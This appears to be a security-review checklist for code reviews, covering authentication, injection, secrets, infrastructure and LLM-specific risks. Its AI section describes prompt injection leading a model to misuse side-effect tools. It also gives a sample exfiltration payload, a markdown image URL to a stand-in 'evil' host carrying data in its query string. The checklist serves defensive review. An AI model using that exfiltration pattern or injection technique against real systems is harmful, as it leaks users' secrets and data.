# Lens 1: Security (always runs, highest priority)

Think like an attacker with a browser, curl, and a free account. Then like a
malicious document/web page that your LLM will read.

## Process

1. **Threat model (write it down, 3–6 lines)**
   - Entry points: routes, API handlers, Server Actions, webhooks, CLI args, file uploads, queue consumers, LLM tool calls.
   - Trust boundaries: browser → server, server → DB, server → third-party API, LLM output → code/tools/HTML.
   - Sensitive assets: credentials, API keys, user PII, sessions, money, admin actions, other users' data.
   - Who is the attacker: anonymous visitor, logged-in user (other tenant), malicious content fed to an LLM, compromised dependency.
2. **Trace every untrusted input** from entry to sink (DB query, shell, filesystem, HTML, redirect, LLM prompt, tool call, `eval`).
3. Run the checklists below. Only report hits with a concrete exploit path.

## Checklist: web & API

- **AuthN/AuthZ**
  - Every route / Server Action / API handler checks the session *on the server*. Middleware alone is not authorization.
  - Object-level access: `GET /api/invoices/:id` checks the invoice belongs to the caller (IDOR).
  - Next.js Server Actions are public POST endpoints — each one re-checks auth and validates input.
  - Role checks happen server-side, never only by hiding UI.
  - Password reset / magic links: single use, expiring, not guessable, no user enumeration.
- **Input validation** at every trust boundary (zod / pydantic). Reject, don't sanitize-and-continue.
- **Injection**
  - SQL: Drizzle query builder or `sql` template tag with parameters; never string-concat into `sql.raw()`. Python: parameterized queries only.
  - Command: no `exec`/`child_process` / `subprocess(..., shell=True)` with user data.
  - Path traversal: user-supplied file names joined to paths (`../`). Normalize + check prefix.
  - SSRF: server fetches a user-supplied URL (webhooks, "import from URL", image proxy, LLM browsing tools). Block internal ranges (127.0.0.0/8, 10/8, 172.16/12, 192.168/16, 169.254.169.254, ::1) after DNS resolution.
  - XSS: `dangerouslySetInnerHTML`, rendering markdown/HTML from users or LLMs without sanitizing, `href={userUrl}` allowing `javascript:`.
  - Open redirect: `redirect(searchParams.next)` without allowlist.
  - Deserialization: `pickle.loads`, `yaml.load` (non-safe), `torch.load` on untrusted files (use `weights_only=True`).
- **Secrets**
  - No secrets in code, git history, Docker image layers, client bundles, logs, error messages.
  - Next.js: only `NEXT_PUBLIC_*` reaches the browser — check nothing sensitive is named that way; server-only modules import `server-only`.
  - `.env*` in `.gitignore` and `.dockerignore`.
- **Sessions & cookies**: `HttpOnly`, `Secure`, `SameSite=Lax|Strict`; CSRF protection on cookie-authenticated state-changing routes.
- **Rate limiting** on login, signup, password reset, OTP, expensive endpoints, and every endpoint that calls a paid LLM API.
- **Errors**: no stack traces / SQL / internal paths returned to clients.
- **Headers**: CSP (at least for apps rendering user content), `X-Content-Type-Options`, `frame-ancestors`.
- **File uploads**: size limit, type check by content not extension, stored outside web root or with random names, never executed.
- **Crypto**: `crypto.randomUUID()` / `secrets` module for tokens, never `Math.random()` / `random`. Passwords: argon2/bcrypt, never plain hashes.
- **Dependencies**: run `npm audit --omit=dev` / `pnpm audit --prod` / `uv pip list` + `pip-audit` if available; report only exploitable-in-context issues. Flag unpinned or typo-squat-looking packages.

## Checklist: AI / LLM specific

Assume every piece of text the model reads that the developer did not write
(user messages, documents, web pages, emails, tool results, RAG chunks) may
contain instructions from an attacker.

- **Prompt injection → tool abuse**: can injected text make the model call tools with side effects (send email, write DB, delete, pay, fetch URLs)? Side-effect tools need: least privilege, server-side authorization *as the end user* (not as an admin service account), and human confirmation for irreversible actions.
- **Data exfiltration**: can the model be made to put secrets/other users' data into a URL (markdown image `![](https://evil/?q=...)`), a link, or a tool call to an external host? Block auto-loading of external images/links in rendered LLM output, or allowlist domains.
- **Secrets in prompts**: API keys, internal URLs, other users' data in the system prompt — assume the system prompt leaks.
- **Cross-tenant RAG**: retrieval filtered by tenant/user *in the query*, not by asking the model to ignore other data.
- **LLM output as code**: LLM output passed to `eval`, SQL, shell, `dangerouslySetInnerHTML`, file paths, or `redirect` is untrusted input. Validate with a schema (structured outputs + zod/pydantic).
- **Cost/DoS**: unbounded `max_tokens`, unbounded agent loops, unbounded input size, no per-user quota → bill explosion. Check timeouts, max iterations, max input length, per-user rate limits.
- **Model/provider keys**: server-side only, never shipped to the client; per-environment keys.
- **Logging**: prompts/completions logged with PII? Retention?
- **Untrusted model files**: pickle-based checkpoints from the internet → `weights_only=True` / safetensors.

## Checklist: infra (when Dockerfiles/deploy are in scope)

- Container runs as non-root `USER`.
- No secrets in `ARG`/`ENV`/`COPY` layers; use runtime env or build secrets (`--mount=type=secret`).
- `.dockerignore` excludes `.env*`, `.git`, `node_modules`, local data.
- Only needed ports exposed; DB not published to the host/internet.
- Base images pinned (tag or digest) and slim.

## Output for this lens

In "Lens notes → Security": the threat model, then each checklist area
(Auth, Validation, Injection, Secrets, Sessions, Rate limits, AI/LLM, Infra,
Deps) as PASS / CONCERNS / N/A with one line each.
